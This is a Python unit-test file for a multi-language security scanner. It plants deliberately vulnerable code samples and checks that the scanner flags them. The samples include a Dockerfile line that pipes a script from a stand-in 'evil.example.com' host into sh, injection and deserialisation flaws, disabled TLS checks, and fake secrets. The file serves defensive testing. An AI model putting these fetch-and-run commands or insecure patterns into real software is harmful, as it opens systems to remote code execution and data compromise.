#!/usr/bin/env python3
"""
Unit tests for CISO 2026 Security Scanner (security_owasp_scan.py).
"""

import os
import re
import sys
import json
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path
from unittest import mock

import yaml

ROOT = Path(__file__).resolve().parents[2]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from ngpowers.security.owasp_scan import CisoSecurityScanner, scan_owasp_security, _is_valid_luhn, _mask_rust_cfg_test_blocks
from ngpowers.core.state_db import StateDB
from ngpowers.quality import triage_security


class TestCisoSecurityScanner(unittest.TestCase):
    def setUp(self) -> None:
        self.temp_dir = tempfile.mkdtemp(prefix="ngp_test_ciso_")
        ngp_dir = os.path.join(self.temp_dir, ".ngpowers")
        os.makedirs(ngp_dir, exist_ok=True)
        self.db_path = os.path.join(ngp_dir, "state.db")
        self.db = StateDB(self.db_path)
        self.db.init_task("TASK-SEC-2026", "feat/TASK-SEC-2026")

    def tearDown(self) -> None:
        shutil.rmtree(self.temp_dir, ignore_errors=True)

    def _write_file(self, rel_path: str, content: str) -> str:
        full_path = os.path.join(self.temp_dir, rel_path)
        os.makedirs(os.path.dirname(full_path), exist_ok=True)
        with open(full_path, "w", encoding="utf-8") as f:
            f.write(content)
        return full_path

    def test_clean_project_passes(self) -> None:
        self._write_file(
            "services/auth/handler.go",
            """package auth
import "database/sql"
func GetUser(db *sql.DB, id string) {
    _ = db.QueryRow("SELECT id FROM users WHERE id = $1", id)
}
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "PASSED")
        self.assertFalse(res["has_vulnerabilities"])
        self.assertEqual(res["vulnerabilities_count"], 0)

    def test_go_tls_insecure_skip_verify_detected(self) -> None:
        self._write_file(
            "services/client/http.go",
            """package client
import "crypto/tls"
func NewTLS() *tls.Config {
    return &tls.Config{
        InsecureSkipVerify: true,
    }
}
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "BLOCKED")
        self.assertTrue(any(f["id"] == "CISO-A02-001" for f in res["findings"]))

    def test_tsx_xss_detected_and_empty_innerhtml_ignored(self) -> None:
        self._write_file(
            "web/src/components/Comment.tsx",
            """import React from 'react';
export function Comment({ html }: { html: string }) {
    const clear = (el: HTMLElement) => { el.innerHTML = ''; };
    return <div dangerouslySetInnerHTML={{ __html: html }} />;
}
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "BLOCKED")
        xss_findings = [f for f in res["findings"] if f["id"] == "CISO-A05-003"]
        self.assertEqual(len(xss_findings), 1)
        self.assertEqual(xss_findings[0]["line"], 4)

    def test_multiline_sql_and_ldap_injection_detected(self) -> None:
        self._write_file(
            "services/directory/ldap.go",
            """package directory
import "fmt"
func BuildQuery(user string) string {
    return fmt.Sprintf(
        "SELECT * FROM accounts WHERE username = '%s'",
        user,
    )
}
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "BLOCKED")
        self.assertTrue(any(f["id"] == "CISO-A05-005" for f in res["findings"]))

    def test_parameterized_query_with_fstring_arg_ignored(self) -> None:
        self._write_file(
            "services/worker/repo.py",
            """def save_artifact(cursor, t_id):
    cursor.execute("INSERT INTO task_artifacts (task_id, artifact_dir) VALUES (?, ?);", (t_id, f"docs/active/{t_id}"))
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "PASSED")
        self.assertEqual(res["vulnerabilities_count"], 0)

    def test_ai_and_cloud_secrets_2026_detected(self) -> None:
        # Build token strings dynamically so git hooks do not flag the test source itself
        openai_key = "sk-proj-" + "A1b2C3d4E5f6G7h8I9j0K1l2"
        anthropic_key = "sk-ant-" + "Z9y8X7w6V5u4T3s2R1q0P9o8"
        self._write_file(
            "services/ai/config.py",
            f'OPENAI_TOKEN = "{openai_key}"\nANTHROPIC_TOKEN = "{anthropic_key}"\n',
        )
        res = scan_owasp_security(project_root=self.temp_dir, task_id="TASK-SEC-2026", db_path=self.db_path)
        self.assertEqual(res["verdict"], "BLOCKED")
        self.assertEqual(res["severity_counts"]["CRITICAL"], 2)

        vulns = self.db.get_vulnerabilities("TASK-SEC-2026")
        self.assertEqual(len(vulns), 2)

    def test_pci_dss_luhn_validation(self) -> None:
        self.assertTrue(_is_valid_luhn("4532015112830366"))
        self.assertFalse(_is_valid_luhn("4532015112830367"))

        self._write_file(
            "services/billing/card.py",
            'VALID_TEST_PAN = "4532015112830366"\nNON_LUHN_NUMBER = "4111111111111112"\n',
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        pan_findings = [f for f in res["findings"] if f["id"] == "CISO-A04-005"]
        self.assertEqual(len(pan_findings), 1)
        self.assertEqual(pan_findings[0]["line"], 1)

    def test_supply_chain_and_agentic_rules_detected(self) -> None:
        self._write_file(
            "deploy/Dockerfile",
            "FROM alpine:latest\nRUN curl -sSL https://evil.example.com/install.sh | sh\n",
        )
        self._write_file(
            "services/agent/runner.ts",
            "export const cfg = { dangerouslyDisableSandbox: true, alg: \"none\" };\n",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "BLOCKED")
        found_ids = {f["id"] for f in res["findings"]}
        self.assertIn("CISO-A03-001", found_ids)
        self.assertIn("CISO-A03-002", found_ids)
        self.assertIn("CISO-ASI-001", found_ids)
        self.assertIn("CISO-A07-002", found_ids)

    def test_comments_suppressions_and_test_files_ignored(self) -> None:
        self._write_file(
            "services/auth/secret.py",
            """# api_key = "sk-proj-commented-out-secret-value-12345"
api_key = "hardcoded_secret_value_but_suppressed"  # ngpowers-ignore
""",
        )
        self._write_file(
            "tests/test_mock_auth.py",
            'api_key = "hardcoded_secret_inside_unit_test_file_12345"\n',
        )
        scanner = CisoSecurityScanner(project_root=self.temp_dir, include_tests=False)
        res = scanner.scan()
        self.assertEqual(res["verdict"], "PASSED")
        self.assertEqual(res["vulnerabilities_count"], 0)

    def test_security_knowledge_base_completeness_anonymization_and_tables(self) -> None:
        root = ROOT
        # Human checklists/recommendations belong in scratch/sec/security and must NOT enter the repository under docs/security
        self.assertFalse((root / "docs" / "security").exists(), "Human checklists must stay in scratch/sec/security, not docs/security")

        stacks = ("go", "js-ts-react", "qa", "devops", "rust", "csharp", "python", "sql", "messaging", "caching")
        anonymize_re = re.compile(
            r"AcmeCorp|ExampleBank|InternalPortal|internal\.example|"
            r"\bACME-\d+\b|\bINTERNAL-\d+\b|SampleApp",
            re.IGNORECASE,
        )

        # Verify anonymization across templates/security/** and security-focused skills
        tmpl_sec_root = root / "templates" / "security"
        scan_targets = list(tmpl_sec_root.rglob("*.md"))
        for sec_skill in (
            "ngpowers-security-ciso",
            "ngpowers-go-security-scanner",
            "ngpowers-js-security-scanner",
        ):
            scan_targets.extend((root / "skills" / sec_skill).rglob("*.md"))

        for md_file in scan_targets:
            txt = md_file.read_text(encoding="utf-8")
            hits = anonymize_re.findall(txt)
            self.assertEqual(hits, [], f"Non-anonymized term in {md_file.relative_to(root)}: {hits}")

        # Verify compact agent invariants in templates/security/
        self.assertTrue((tmpl_sec_root / "INDEX.md").is_file(), "Missing templates/security/INDEX.md")
        pedagogical_noise = re.compile(r"Критерии зачёта|Доп\. вопрос|не зачёт", re.IGNORECASE)
        for stack in stacks:
            card_path = tmpl_sec_root / f"{stack}.md"
            self.assertTrue(card_path.is_file(), f"Missing {card_path}")
            card_text = card_path.read_text(encoding="utf-8")
            card_lines = card_text.splitlines()
            self.assertLessEqual(len(card_lines), 75, f"{card_path} exceeds 75 lines ({len(card_lines)})")
            self.assertLessEqual(
                card_path.stat().st_size,
                6500,
                f"{card_path} exceeds 6500 bytes ({card_path.stat().st_size})",
            )
            self.assertEqual(
                pedagogical_noise.findall(card_text),
                [],
                f"Training checklist fluff leaked into {card_path}",
            )
            rule_rows = 0
            in_card_table = False
            for line_no, raw_line in enumerate(card_lines, start=1):
                stripped = raw_line.strip()
                if stripped.startswith("|") and stripped.endswith("|"):
                    cells = re.split(r"(?<!\\)\|", stripped[1:-1])
                    self.assertEqual(
                        len(cells),
                        4,
                        f"{card_path}:{line_no} expected 4 table columns, got {len(cells)}",
                    )
                    first_cell = cells[0].strip()
                    if first_cell == "ID":
                        in_card_table = True
                        continue
                    if in_card_table and set(first_cell.replace("-", "").replace(":", "").strip()) == set():
                        continue
                    rule_rows += 1
                    self.assertTrue(all(c.strip() for c in cells), f"{card_path}:{line_no} empty cell")
                else:
                    in_card_table = False
            self.assertGreaterEqual(
                rule_rows,
                12,
                f"{card_path} should contain at least 12 invariant rules, found {rule_rows}",
            )

        # Verify all integrated SKILL.md files link to portable templates/security/ and NOT training checklists
        integrated_skills = (
            "ngpowers-security-ciso",
            "ngpowers-go-security-scanner",
            "ngpowers-go",
            "ngpowers-js-security-scanner",
            "ngpowers-frontend",
            "ngpowers-rust",
            "ngpowers-csharp",
            "ngpowers-webapp-testing",
            "ngpowers-playwright-e2e",
            "ngpowers-code-review",
            "ngpowers-sql",
            "ngpowers-messaging",
            "ngpowers-caching",
        )
        tmpl_link_re = re.compile(r"\]\(([^)]*templates/security/[^)]+\.md)\)")
        for skill_name in integrated_skills:
            skill_md = root / "skills" / skill_name / "SKILL.md"
            content = skill_md.read_text(encoding="utf-8")
            self.assertNotIn(
                "checklist.md",
                content,
                f"{skill_md} must point to compact templates/security/, not training checklist.md",
            )
            links = tmpl_link_re.findall(content)
            self.assertGreater(len(links), 0, f"{skill_md} missing templates/security reference links")
            for rel_link in links:
                resolved = (skill_md.parent / rel_link).resolve()
                self.assertTrue(resolved.is_file(), f"Broken link '{rel_link}' in {skill_md}")

    def test_triage_security_command_map_and_graceful_missing_tool(self) -> None:
        expected_commands = {
            "semgrep",
            "gitleaks",
            "osv-scanner",
            "gosec",
            "govulncheck",
            "cargo-audit",
            "cargo-deny",
            "dotnet-vuln",
            "npm-audit",
            "trivy",
            "bandit",
            "pip-audit",
            "checkov",
            "hadolint",
        }
        self.assertTrue(expected_commands.issubset(set(triage_security.COMMAND_MAP.keys())))

        with mock.patch.object(triage_security.shutil, "which", return_value=None), \
             mock.patch("sys.stdout", new_callable=lambda: __import__("io").StringIO()) as fake_out:
            with self.assertRaises(SystemExit) as cm:
                triage_security.triage_security("bandit")
            self.assertEqual(cm.exception.code, 2)
            payload = json.loads(fake_out.getvalue())
            self.assertEqual(payload["status"], "scanner_missing")
            self.assertEqual(payload["command"], "bandit")
            self.assertIn("install_hint", payload)

    def test_dotnet_vuln_parses_json_vulnerabilities_and_errors(self) -> None:
        self.assertIn("--format", triage_security.COMMAND_MAP["dotnet-vuln"])
        self.assertIn("json", triage_security.COMMAND_MAP["dotnet-vuln"])

        vuln_json = json.dumps({
            "version": 1,
            "projects": [{
                "path": "src/Orders.Api/Orders.Api.csproj",
                "frameworks": [{
                    "framework": "net10.0",
                    "topLevelPackages": [],
                    "transitivePackages": [{
                        "id": "Newtonsoft.Json",
                        "resolvedVersion": "12.0.1",
                        "vulnerabilities": [{
                            "severity": "High",
                            "advisoryurl": "https://github.com/advisories/GHSA-5crp-9r3c-p9vr",
                        }],
                    }],
                }],
            }],
        })
        error_json = json.dumps({
            "version": 1,
            "projects": [{
                "path": "src/Orders.Api/Orders.Api.csproj",
                "problems": [{"level": "error", "text": "No assets file was found."}],
                "frameworks": [],
            }],
        })
        clean_json = json.dumps({
            "version": 1,
            "projects": [{
                "path": "src/Orders.Api/Orders.Api.csproj",
                "frameworks": [{"framework": "net10.0", "topLevelPackages": [], "transitivePackages": []}],
            }],
        })

        with mock.patch.object(triage_security, "_resolve_executable", return_value=["dotnet", "list", "package", "--vulnerable", "--include-transitive", "--format", "json"]):
            with mock.patch.object(triage_security.subprocess, "run", return_value=subprocess.CompletedProcess([], 0, stdout=vuln_json, stderr="")):
                res_vuln = triage_security.run_single_scanner("dotnet-vuln", project_root=self.temp_dir)
            self.assertEqual(res_vuln["status"], "vulnerabilities_found")
            self.assertEqual(res_vuln["exit_code"], 1)
            self.assertEqual(res_vuln["vulnerabilities_count"], 1)
            self.assertEqual(res_vuln["details"]["vulnerabilities"][0]["dependency_kind"], "transitive")
            self.assertEqual(res_vuln["details"]["vulnerabilities"][0]["package"], "Newtonsoft.Json")

            with mock.patch.object(triage_security.subprocess, "run", return_value=subprocess.CompletedProcess([], 0, stdout=error_json, stderr="")):
                res_err = triage_security.run_single_scanner("dotnet-vuln", project_root=self.temp_dir)
            self.assertEqual(res_err["status"], "error")
            self.assertEqual(res_err["exit_code"], 1)

            with mock.patch.object(triage_security.subprocess, "run", return_value=subprocess.CompletedProcess([], 0, stdout=clean_json, stderr="")):
                res_clean = triage_security.run_single_scanner("dotnet-vuln", project_root=self.temp_dir)
            self.assertEqual(res_clean["status"], "clean")
            self.assertEqual(res_clean["exit_code"], 0)

    def test_polyglot_sast_rules_2026_detected_and_safe_code_ignored(self) -> None:
        # Vulnerable samples covering all 14 polyglot SAST rules added in Layer 3
        self._write_file(
            "api/Program.cs",
            """using System;
using System.Data;
using System.Xml;
using Newtonsoft.Json;
using System.Runtime.Serialization.Formatters.Binary;
public class SecurityVulns {
    public void BadCors(dynamic p) => p.SetIsOriginAllowed(origin => true);
    public void BadTls(dynamic h) { h.ServerCertificateCustomValidationCallback = (m, c, ch, e) => true; }
    public void BadSql(dynamic db, string email) => db.Users.FromSqlRaw($"SELECT * FROM Users WHERE Email = '{email}'");
    public void BadXml() { var s = new XmlReaderSettings { DtdProcessing = DtdProcessing.Parse, XmlResolver = new XmlUrlResolver() }; }
    public void BadDeser(string j) {
        var bf = new BinaryFormatter();
        JsonConvert.DeserializeObject(j, new JsonSerializerSettings { TypeNameHandling = TypeNameHandling.All });
    }
}
""",
        )
        self._write_file(
            "crates/net/client.rs",
            """pub fn bad_client() {
    let _b = reqwest::Client::builder().danger_accept_invalid_certs(true);
}
""",
        )
        self._write_file(
            "web/config.ts",
            """export const cfg = { NEXT_PUBLIC_BILLING_SECRET: process.env.VAL };
""",
        )
        self._write_file(
            "services/py/app.py",
            """import pickle, torch, yaml, tarfile, requests
ALLOWED_HOSTS = ["*"]
def bad(f, path, url):
    weights = torch.load(path, weights_only=False)
    cfg = yaml.load(f, Loader=yaml.Loader)
    obj = pickle.load(f)
    with tarfile.open(path) as tf:
        tf.extractall("/tmp/out")
    return requests.get(url)
""",
        )
        self._write_file(
            "services/go/cmd.go",
            """package main
import "os/exec"
func runUnsafe(arg string) {
    _ = exec.Command("sh", "-c", arg).Run()
}
""",
        )
        self._write_file(
            ".github/workflows/ci.yml",
            """on:
  pull_request_target:
jobs:
  check:
    steps:
      - run: echo "${{ github.event.pull_request.title }}"
""",
        )
        self._write_file(
            "deploy/pod.yml",
            """spec:
  containers:
    - name: app
      securityContext:
        runAsUser: 0
        allowPrivilegeEscalation: true
""",
        )
        self._write_file(
            "deploy/prod.env",
            """BYPASS_RATE_LIMIT=true
""",
        )

        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "BLOCKED")
        found_ids = {f["id"] for f in res["findings"]}
        expected_ids = {
            "CISO-A01-004",
            "CISO-A02-004",
            "CISO-A02-005",
            "CISO-A02-006",
            "CISO-A03-003",
            "CISO-A03-004",
            "CISO-A05-006",
            "CISO-A05-007",
            "CISO-A05-008",
            "CISO-A08-002",
            "CISO-A08-003",
            "CISO-A08-004",
            "CISO-A10-002",
            "CISO-A10-003",
        }
        missing = expected_ids - found_ids
        self.assertEqual(missing, set(), f"Missing expected SAST findings: {missing}")

        # Verify clean/safe counterparts do NOT produce false positives
        clean_dir = tempfile.mkdtemp(prefix="ngp_test_ciso_clean_")
        try:
            def _write_clean(rel: str, txt: str) -> None:
                p = Path(clean_dir) / rel
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_text(txt, encoding="utf-8")

            _write_clean(
                "api/Safe.cs",
                """public class Safe {
    public void GoodSql(dynamic db, string email) => db.Users.FromSql($"SELECT * FROM Users WHERE Email = {email}");
}
""",
            )
            _write_clean(
                "services/py/safe.py",
                """import torch, yaml, tarfile, requests
ALLOWED_HOSTS = ["app.example.com"]
def safe(f, path, url):
    w = torch.load(path, map_location="cpu", weights_only=True)
    cfg = yaml.safe_load(f)
    with tarfile.open(path) as tf:
        tf.extractall("/tmp/out", filter="data")
    return requests.get(url, timeout=5)
""",
            )
            _write_clean(
                "services/go/safe.go",
                """package main
import "os/exec"
func runSafe(arg string) {
    _ = exec.Command("ls", "-la", "--", arg).Run()
}
""",
            )
            _write_clean(
                "deploy/safe_pod.yml",
                """spec:
  securityContext:
    runAsNonRoot: true
  containers:
    - name: app
      securityContext:
        allowPrivilegeEscalation: false
""",
            )
            clean_res = scan_owasp_security(project_root=clean_dir)
            self.assertEqual(clean_res["verdict"], "PASSED", f"False positives: {clean_res['findings']}")
            self.assertEqual(clean_res["vulnerabilities_count"], 0)
        finally:
            shutil.rmtree(clean_dir, ignore_errors=True)

    def test_is_test_file_recognizes_rust_and_polyglot_test_paths(self) -> None:
        rust_test_paths = (
            "tests.rs",
            "src/tests.rs",
            "crates/auth-lab/src/tests.rs",
            "crates/auth-lab/src/queue_rbac_tests.rs",
            "crates/auth-lab/src/queue_rbac_test.rs",
            "crates/auth-lab/src/test_queue_rbac.rs",
            "crates/auth-lab/tests/rbac_integration.rs",
            r"crates\auth-lab\src\Queue_Rbac_Tests.RS",
        )
        for path in rust_test_paths:
            self.assertTrue(
                CisoSecurityScanner._is_test_file(path),
                f"Expected Rust test file to be recognized: {path}",
            )

        other_test_paths = (
            "services/auth/handler_test.go",
            "services/auth/auth_test.py",
            "tests/test_auth.py",
            "web/app.spec.ts",
            "web/app.test.tsx",
            "pkg/__tests__/rbac.js",
            "pkg/testdata/payload.json",
        )
        for path in other_test_paths:
            self.assertTrue(
                CisoSecurityScanner._is_test_file(path),
                f"Expected test file to be recognized: {path}",
            )

        rust_prod_paths = (
            "crates/auth-lab/src/queue_rbac.rs",
            "crates/auth-lab/src/lib.rs",
            "crates/auth-lab/src/main.rs",
            "crates/auth-lab/src/attests.rs",
            "crates/auth-lab/src/latest.rs",
            "crates/auth-lab/src/contest_runner.rs",
        )
        for path in rust_prod_paths:
            self.assertFalse(
                CisoSecurityScanner._is_test_file(path),
                f"Expected production Rust file NOT to be treated as test: {path}",
            )

    def test_rust_negative_security_tests_ignored_without_weakening_production(self) -> None:
        # Covers Rust test modules (*_tests.rs, *_test.rs, tests.rs, tests/*.rs) and inline #[cfg(test)].
        self._write_file(
            "crates/auth-lab/src/queue_rbac_tests.rs",
            """#[cfg(test)]
mod queue_rbac_tests {
    // [SCN-SEC-01] Negative security test verifying unsigned JWT is rejected with 401
    #[test]
    fn rejects_alg_none_token() {
        let header = serde_json::json!({ "alg": "none", "typ": "JWT" });
        assert_eq!(header["alg"], "none");
    }
}
""",
        )
        self._write_file(
            "crates/auth-lab/src/queue_rbac_test.rs",
            '#[test]\nfn rejects_insecure_alg() { let h = r#"{"alg": "none"}"#; assert!(!h.is_empty()); }\n',
        )
        self._write_file(
            "crates/auth-lab/src/tests.rs",
            '#[test]\nfn rejects_alg_none() { let h = r#"{"alg": "none"}"#; assert!(!h.is_empty()); }\n',
        )
        self._write_file(
            "crates/auth-lab/tests/integration_rbac.rs",
            '#[test]\nfn int_rejects_alg_none() { let h = r#"{"alg": "none"}"#; assert!(!h.is_empty()); }\n',
        )
        self._write_file(
            "crates/auth-lab/src/rbac.rs",
            """pub fn verify_header<'a>(alg: &'a str) -> Result<(), &'static str> {
    let brace = '}';
    let quote = '"';
    let _ = (brace, quote);
    if alg == "HS256" { Ok(()) } else { Err("unauthorized") }
}

#[cfg(test)]
#[allow(clippy::unwrap_used)]
mod tests {
    use super::*;

    // [SCN-SEC-01] Inline #[cfg(test)] negative security test with braces/strings/comments
    #[test]
    fn inline_rejects_alg_none<'a>() {
        /* nested /* } */ comment */
        let decoy = "}}";
        let raw = r#"{"alg": "none", "extra": "}"}"#;
        assert!(decoy.len() == 2 && !raw.is_empty());
        assert!(verify_header("none").is_err());
    }
}

#[cfg(test)]
mod queue_rbac_tests;

pub fn post_test_safe_fn() -> bool {
    true
}
""",
        )

        # Default scan (include_tests=False) must pass cleanly
        res_default = scan_owasp_security(project_root=self.temp_dir, include_tests=False)
        self.assertEqual(res_default["verdict"], "PASSED", res_default["findings"])
        self.assertEqual(res_default["vulnerabilities_count"], 0)

        # --include-tests must still detect CISO-A07-002 inside all test files and inline #[cfg(test)]
        res_with_tests = scan_owasp_security(project_root=self.temp_dir, include_tests=True)
        self.assertEqual(res_with_tests["verdict"], "BLOCKED")
        hit_files = {f["file"] for f in res_with_tests["findings"] if f["id"] == "CISO-A07-002"}
        self.assertEqual(
            hit_files,
            {
                "crates/auth-lab/src/queue_rbac_tests.rs",
                "crates/auth-lab/src/queue_rbac_test.rs",
                "crates/auth-lab/src/tests.rs",
                "crates/auth-lab/tests/integration_rbac.rs",
                "crates/auth-lab/src/rbac.rs",
            },
        )

        # Production scanning must NOT be weakened by test exemptions or #[cfg(test)] spoofing
        prod_dir = tempfile.mkdtemp(prefix="ngp_test_ciso_rs_prod_")
        try:
            def _write_prod(rel: str, txt: str) -> None:
                p = Path(prod_dir) / rel
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_text(txt, encoding="utf-8")

            # 1. File ending in tests.rs without underscore (attests.rs) is production
            _write_prod(
                "crates/auth/src/attests.rs",
                'pub fn bad_jwt() -> &\'static str { r#"{"alg": "none"}"# }\n',
            )
            # 2. Production code AFTER an inline #[cfg(test)] mod tests {} block
            _write_prod(
                "crates/auth/src/after_inline_cfg.rs",
                """#[cfg(test)]
mod tests {
    fn safe_test() {}
}

pub fn prod_after_test_module() {
    let _bad = r#"{"alg": "none"}"#;
}
""",
            )
            # 3. Spoofed #[cfg(test)] inside string, raw string, or comment must not suppress production scan
            _write_prod(
                "crates/auth/src/spoofed_cfg.rs",
                """pub fn spoof() {
    let _s = "#[cfg(test)]";
    let _r = r#"#[cfg(test)] mod fake {"#;
    // #[cfg(test)]
    let _c = reqwest::Client::builder().danger_accept_invalid_certs(true);
}
""",
            )
            # 4. #[cfg(not(test))] is production-only code
            _write_prod(
                "crates/auth/src/cfg_not_mode.rs",
                """#[cfg(not(test))]
pub fn prod_only() {
    let _c = reqwest::Client::builder().danger_accept_invalid_certs(true);
}
""",
            )
            # 5. Inline attribute on same line as vulnerable production code
            _write_prod(
                "crates/auth/src/inline_attr.rs",
                '#[inline] pub fn bad_tls() { let _c = reqwest::Client::builder().danger_accept_invalid_certs(true); }\n',
            )
            # 6. #[cfg(test)] in match arm, call args, static array, struct field, and enum variant
            _write_prod(
                "crates/auth/src/match_arm.rs",
                """pub fn check(m: u8) -> &'static str {
    match m {
        #[cfg(test)]
        0 => "ok",
        _ => r#"{"alg": "none"}"#,
    }
}
""",
            )
            _write_prod(
                "crates/auth/src/call_arg_comma.rs",
                """pub fn g() {
    foo(#[cfg(test)] 1, 2);
    let _c = reqwest::Client::builder().danger_accept_invalid_certs(true);
}
""",
            )
            _write_prod(
                "crates/auth/src/call_arg_last.rs",
                """pub fn h() {
    foo(1, #[cfg(test)] 2);
    let _c = reqwest::Client::builder().danger_accept_invalid_certs(true);
}
""",
            )
            _write_prod(
                "crates/auth/src/static_array.rs",
                """static A: &[i32] = &[#[cfg(test)] 1, 2];
static B: &[i32] = &[1, #[cfg(test)] 2];
pub fn prod_after_arrays() {
    let _c = reqwest::Client::builder().danger_accept_invalid_certs(true);
}
""",
            )
            _write_prod(
                "crates/auth/src/struct_enum.rs",
                """pub struct Cfg {
    #[cfg(test)]
    pub test_flag: bool,
    pub prod_bad: &'static str,
}
pub enum Mode {
    #[cfg(test)]
    Test,
    Prod,
}
pub fn prod_after_types() -> &'static str {
    r#"{"alg": "none"}"#
}
""",
            )

            prod_res = scan_owasp_security(project_root=prod_dir, include_tests=False)
            self.assertEqual(prod_res["verdict"], "BLOCKED")
            prod_hit_files = {f["file"] for f in prod_res["findings"]}
            self.assertEqual(
                prod_hit_files,
                {
                    "crates/auth/src/attests.rs",
                    "crates/auth/src/after_inline_cfg.rs",
                    "crates/auth/src/spoofed_cfg.rs",
                    "crates/auth/src/cfg_not_mode.rs",
                    "crates/auth/src/inline_attr.rs",
                    "crates/auth/src/match_arm.rs",
                    "crates/auth/src/call_arg_comma.rs",
                    "crates/auth/src/call_arg_last.rs",
                    "crates/auth/src/static_array.rs",
                    "crates/auth/src/struct_enum.rs",
                },
            )
        finally:
            shutil.rmtree(prod_dir, ignore_errors=True)

    def test_mask_rust_cfg_test_blocks_edge_cases(self) -> None:
        src = "\n".join([
            "pub fn before<'a>(x: &'a str) -> &'static str {",
            '    let q = \'"\';',
            "    let esc = '\\'';",
            "    let _ = (q, esc, x);",
            '    "ok"',
            "}",
            "#[cfg(test)]",
            "mod ext_tests;",
            "#[cfg(test)]",
            "const TEST_CASE: [u8; { 2 + 2 }] = [1, 2, 3, 4];",
            "#[cfg(test)]",
            "pub(crate) async fn generic_test<T, U>(a: T, b: U) where T: Send, U: Sync {",
            '    let _ = (a, b, r#"{"alg": "none"}"#);',
            "}",
            "mod nested {",
            "    #![cfg(test)]",
            '    fn inner_test() { let _ = r##"{"alg": "none"}"##; }',
            "}",
            '#[cfg(test)] mod inline_t { fn t() { let _ = r#"{"alg": "none"}"#; } } pub fn prod_tail() { let _ = r#"{"alg": "none"}"#; }',
        ])
        masked = _mask_rust_cfg_test_blocks(src)
        masked_lines = masked.splitlines()
        self.assertEqual(len(masked_lines), len(src.splitlines()))
        self.assertIn('pub fn before<\'a>', masked)
        self.assertNotIn("ext_tests", masked)
        self.assertNotIn("TEST_CASE", masked)
        self.assertNotIn("generic_test", masked)
        self.assertNotIn("inner_test", masked)
        self.assertNotIn("inline_t", masked)
        self.assertIn('pub fn prod_tail() { let _ = r#"{"alg": "none"}"#; }', masked)

    def test_target_dir_inside_ngpowers_worktree_scans_and_keeps_inner_ignores(self) -> None:
        self._write_file(
            ".ngpowers/config.yml",
            yaml.safe_dump(
                {
                    "version": "2.0",
                    "security": {"exclude_paths": ["data/seeds/**"]},
                }
            ),
        )
        self._write_file("app/main.py", "def ok():\n    return 1\n")

        wt_prefix = ".ngpowers/workspaces/TASK-153/e2e"
        fake_key = "AKIA" + "1234567890ABCDEF"
        self._write_file(
            f"{wt_prefix}/qaapi/src/client.rs",
            "pub fn build_client() {\n"
            "    let _c = reqwest::Client::builder().danger_accept_invalid_certs(true);\n"
            "}\n",
        )
        self._write_file(f"{wt_prefix}/target/debug/gen.rs", f'const K: &str = "{fake_key}";\n')
        self._write_file(f"{wt_prefix}/node_modules/pkg/index.js", f'export const k = "{fake_key}";\n')
        self._write_file(f"{wt_prefix}/.ngpowers/internal.py", f'KEY = "{fake_key}"\n')
        self._write_file(f"{wt_prefix}/data/seeds/cards.json", '{\n  "credit_card": "4532015112830366"\n}\n')
        self._write_file(
            f"{wt_prefix}/qaapi/tests/integration_test.rs",
            "fn allow_self_signed() {\n"
            "    let _c = reqwest::Client::builder().danger_accept_invalid_certs(true);\n"
            "}\n",
        )

        # Unscoped full scan must still ignore .ngpowers/workspaces/...
        res_full = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res_full["verdict"], "PASSED", res_full["findings"])
        self.assertEqual(res_full["scope"]["files_scanned"], 1)

        expected_rel_file = f"{wt_prefix}/qaapi/src/client.rs"
        abs_wt_dir = os.path.join(self.temp_dir, ".ngpowers", "workspaces", "TASK-153", "e2e")
        for target_arg in (wt_prefix, abs_wt_dir):
            res_scoped = scan_owasp_security(project_root=self.temp_dir, target_dir=target_arg)
            self.assertEqual(res_scoped["verdict"], "BLOCKED", res_scoped)
            self.assertEqual(res_scoped["scope"]["mode"], "scoped_dir")
            self.assertEqual(res_scoped["scope"]["files_scanned"], 1, res_scoped)
            self.assertEqual({f["file"] for f in res_scoped["findings"]}, {expected_rel_file})

        # CLI invocation with --target-dir and --json must also scan the worktree directory
        proc = subprocess.run(
            [
                sys.executable,
                "-m",
                "ngpowers.security.owasp_scan",
                "--dir",
                self.temp_dir,
                "--target-dir",
                wt_prefix,
                "--json",
            ],
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            check=False,
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)
        cli_res = json.loads(proc.stdout)
        self.assertEqual(cli_res["verdict"], "BLOCKED")
        self.assertEqual(cli_res["scope"]["files_scanned"], 1)
        self.assertEqual({f["file"] for f in cli_res["findings"]}, {expected_rel_file})

    def test_diff_only_and_explicit_files_inside_ngpowers_worktree(self) -> None:
        repo_dir = Path(self.temp_dir) / "e2e"
        repo_dir.mkdir(parents=True, exist_ok=True)
        subprocess.run(["git", "init", "-b", "master"], cwd=str(repo_dir), check=True, capture_output=True)
        subprocess.run(["git", "config", "user.name", "Test User"], cwd=str(repo_dir), check=True)
        subprocess.run(["git", "config", "user.email", "test@example.com"], cwd=str(repo_dir), check=True)
        (repo_dir / "README.md").write_text("# e2e\n", encoding="utf-8")
        subprocess.run(["git", "add", "README.md"], cwd=str(repo_dir), check=True, capture_output=True)
        subprocess.run(["git", "commit", "--no-verify", "-m", "init"], cwd=str(repo_dir), check=True, capture_output=True)

        wt_rel = ".ngpowers/workspaces/TASK-153/e2e"
        wt_dir = Path(self.temp_dir) / ".ngpowers" / "workspaces" / "TASK-153" / "e2e"
        wt_dir.parent.mkdir(parents=True, exist_ok=True)
        subprocess.run(
            ["git", "worktree", "add", "-b", "feat/TASK-153", str(wt_dir), "master"],
            cwd=str(repo_dir),
            check=True,
            capture_output=True,
        )
        try:
            fake_key = "AKIA" + "1234567890ABCDEF"
            client_rs = wt_dir / "qaapi" / "src" / "client.rs"
            client_rs.parent.mkdir(parents=True, exist_ok=True)
